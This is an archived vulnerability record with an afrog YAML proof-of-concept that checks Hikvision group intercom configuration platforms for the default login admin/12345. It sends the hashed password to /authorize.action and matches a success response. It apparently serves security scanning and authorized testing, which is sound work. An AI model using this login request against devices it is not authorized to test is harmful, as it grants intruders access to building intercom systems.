---
title: 'hikvision-intercom-service-default-password: Hikvision Intercom Service Default Password'
cve: ''
severity: 高危
type: ''
vendor: 海康威视
product: Hikvision Intercom Service
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/hikvision-intercom-service-default-password.yaml
biupoc_url: https://poc.biu.life/ti/xF-MSo6gDWspKWq0z0zDslLlT_jtk8j7FKoEjeS28SlXMZA4w_DhWbmGz2cOLNXio7nGkQcnTApVtU4KPA-02eQAz85sdGhKo8bmBJYVx3xjvUHzrLcG5A
references:
- https://www.123securityproducts.com/blogs/post/how-to-reset-hikvision-password.html
- https://assets.hikvision.com/prd/public/all/doc/m000066094/UD22939B-A_Baseline_Video-Intercom-Indoor-Station-R0-Platform_Configuration-Guide_V2.1.14_20221117.pdf
- https://www.use-ip.co.uk/forum/threads/door-station-unit-ds-kd8003-password-reset-issue.11277/
- https://www.youtube.com/watch?v=q1I_4-rtmos
- https://www.hikvisioneurope.com/eu/portal/portal/Technical%20Materials/07%20%20Video%20Intercom/03%20%20How%20to%20Guidance/1st%20Gen/How%20to%20set%20door%20station%20%20password%20on%20indoor%20station.pdf
- https://athena-visiotech.s3-eu-west-1.amazonaws.com/D-zKNW4BXMabHTvR0GCl/SF-VIDISPXX%20ConfigurationGuide.pdf
- https://www.securitywholesalers.com.au/wp-content/uploads/2019/10/Intercom-GEN2-Indoor-Configuration-Guide.pdf
- https://www.videoexpertsgroup.com/glossary/hikvision-default-ip-username-password-port
- https://www.hikvision.com/content/dam/hikvision/pl/firmware/Video-Intercom-Villa-Door-Station_User-Manual_V2.2.65_20250625.pdf
- https://www.youtube.com/watch?v=ADd6s5Mfj28
---

# hikvision-intercom-service-default-password: Hikvision Intercom Service Default Password

> 数据来源：[BiuPoC](https://poc.biu.life/ti/xF-MSo6gDWspKWq0z0zDslLlT_jtk8j7FKoEjeS28SlXMZA4w_DhWbmGz2cOLNXio7nGkQcnTApVtU4KPA-02eQAz85sdGhKo8bmBJYVx3xjvUHzrLcG5A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Hikvision Intercom Service
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

app="HIKVISION-群组对讲服务配置平台" admin/12345

## PoC

```yaml
id: hikvision-intercom-service-default-password

info:
  name: Hikvision Intercom Service Default Password
  author: xueba
  severity: high
  verified: true
  description: |-
    app="HIKVISION-群组对讲服务配置平台" admin/12345
  tags: hikvision,default-login
  created: 2023/06/24

rules:
  r0:
    request:
      method: POST
      path: /authorize.action
      body: |
        username=admin&userpsw=827ccb0eea8a706c4c34a16891f84e7b&language=zh_cn
    expression: response.status == 200 && "\"success\":(.*?)true,(.*?)\"msg\":(.*?)\"OK\"".bmatches(response.body)
expression: r0()
```

独立文件：[`pocs/2025/2025_hikvision-intercom-service-default-password-hikvision-intercom-service-default-password.yaml`](../../pocs/2025/2025_hikvision-intercom-service-default-password-hikvision-intercom-service-default-password.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/hikvision-intercom-service-default-password.yaml
- https://www.123securityproducts.com/blogs/post/how-to-reset-hikvision-password.html
- https://assets.hikvision.com/prd/public/all/doc/m000066094/UD22939B-A_Baseline_Video-Intercom-Indoor-Station-R0-Platform_Configuration-Guide_V2.1.14_20221117.pdf
- https://www.use-ip.co.uk/forum/threads/door-station-unit-ds-kd8003-password-reset-issue.11277/
- https://www.youtube.com/watch?v=q1I_4-rtmos
- https://www.hikvisioneurope.com/eu/portal/portal/Technical%20Materials/07%20%20Video%20Intercom/03%20%20How%20to%20Guidance/1st%20Gen/How%20to%20set%20door%20station%20%20password%20on%20indoor%20station.pdf
- https://athena-visiotech.s3-eu-west-1.amazonaws.com/D-zKNW4BXMabHTvR0GCl/SF-VIDISPXX%20ConfigurationGuide.pdf
- https://www.securitywholesalers.com.au/wp-content/uploads/2019/10/Intercom-GEN2-Indoor-Configuration-Guide.pdf
- https://www.videoexpertsgroup.com/glossary/hikvision-default-ip-username-password-port
- https://www.hikvision.com/content/dam/hikvision/pl/firmware/Video-Intercom-Villa-Door-Station_User-Manual_V2.2.65_20250625.pdf
- https://www.youtube.com/watch?v=ADd6s5Mfj28
